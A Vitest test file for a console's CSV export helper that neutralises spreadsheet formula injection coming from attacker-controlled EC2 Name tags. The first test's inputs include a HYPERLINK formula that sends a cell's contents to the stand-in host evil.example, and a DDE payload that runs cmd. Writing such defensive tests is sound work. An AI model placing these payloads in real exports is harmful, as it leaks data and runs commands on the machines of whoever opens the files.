/**
 * R-63: the Findings CSV was formula-injectable. A cell is the engine's resource name,
 * and for an EC2 check that is the instance's Name tag, which anyone with
 * ec2:CreateTags on one instance controls. A spreadsheet evaluates a quoted field that
 * begins with = + - @ (and a tab or CR), so the export opened as live formulas.
 *
 * lib/csv.ts neutralises those cells with a leading apostrophe (OWASP, "CSV
 * Injection") and quotes every field. routes/Reports.tsx is the console's only CSV
 * export; the last test holds every CSV the console builds to this helper.
 */
import { describe, it, expect } from 'vitest'
import fs from 'node:fs'
import path from 'node:path'
import { csvCell, toCsv } from './csv'

describe('R-63 csvCell neutralises formula triggers', () => {
  it('prefixes a cell starting with = + - @ tab or CR with an apostrophe', () => {
    expect(csvCell('=HYPERLINK("https://evil.example/?"&A1,"open")'))
      .toBe(`"'=HYPERLINK(""https://evil.example/?""&A1,""open"")"`)
    expect(csvCell("=cmd|' /C calc'!A0")).toBe(`"'=cmd|' /C calc'!A0"`)
    expect(csvCell('+1+1')).toBe(`"'+1+1"`)
    expect(csvCell('-2+3')).toBe(`"'-2+3"`)
    expect(csvCell('@SUM(A1:A2)')).toBe(`"'@SUM(A1:A2)"`)
    expect(csvCell('\t=1+1')).toBe(`"'\t=1+1"`)
    expect(csvCell('\r=1+1')).toBe(`"'\r=1+1"`)
  })

  it('leaves ordinary values alone, apart from quoting', () => {
    expect(csvCell('IAM-01')).toBe('"IAM-01"')
    expect(csvCell('arn:aws:iam::123456789012:role/x')).toBe('"arn:aws:iam::123456789012:role/x"')
    expect(csvCell('a=b')).toBe('"a=b"')        // a trigger only counts at the start
    expect(csvCell('')).toBe('""')
    expect(csvCell(null)).toBe('""')
    expect(csvCell(undefined)).toBe('""')
  })

  it('quotes commas, quotes and newlines so a cell cannot spill into the next', () => {
    expect(csvCell('a,b')).toBe('"a,b"')
    expect(csvCell('say "hi"')).toBe('"say ""hi"""')
    expect(csvCell('line1\nline2')).toBe('"line1\nline2"')
  })

  it('a number is a number: no apostrophe on a negative count', () => {
    expect(csvCell(3)).toBe('"3"')
    expect(csvCell(-1)).toBe('"-1"')
  })
})

describe('R-63 toCsv', () => {
  it('neutralises every cell, the header row included', () => {
    const out = toCsv([['check_id', 'affected'], ['EC2-01', '=HYPERLINK("x")|web-1']])
    expect(out).toBe(`"check_id","affected"\n"EC2-01","'=HYPERLINK(""x"")|web-1"`)
  })

  it('no row of the output starts a cell with a bare trigger', () => {
    const evil = ['=1+1', '+1', '-1+1', '@x', '\t=1', '\r=1']
    const out = toCsv([evil])
    for (const cell of out.split(',')) expect(cell).toMatch(/^"'/)
  })
})

describe('R-63 every CSV the console builds goes through lib/csv', () => {
  it('no source file builds a CSV of its own', () => {
    const SRC = path.resolve(__dirname, '..')
    const files: string[] = []
    const walk = (d: string) => {
      for (const e of fs.readdirSync(d, { withFileTypes: true })) {
        const p = path.join(d, e.name)
        if (e.isDirectory()) walk(p)
        else if (/\.tsx?$/.test(e.name) && !/\.test\.tsx?$/.test(e.name)) files.push(p)
      }
    }
    walk(SRC)
    const offenders = files.filter((f) => {
      if (f.endsWith(path.join('lib', 'csv.ts'))) return false
      const src = fs.readFileSync(f, 'utf8')
      // a CSV is built where the text/csv type is named or a .csv file is offered;
      // such a file must take its rows from lib/csv
      return /text\/csv|\.csv[`'"]/.test(src) && !/from ['"][./]*(lib\/)?csv['"]/.test(src)
    })
    expect(offenders.map((f) => path.relative(SRC, f))).toEqual([])
  })
})
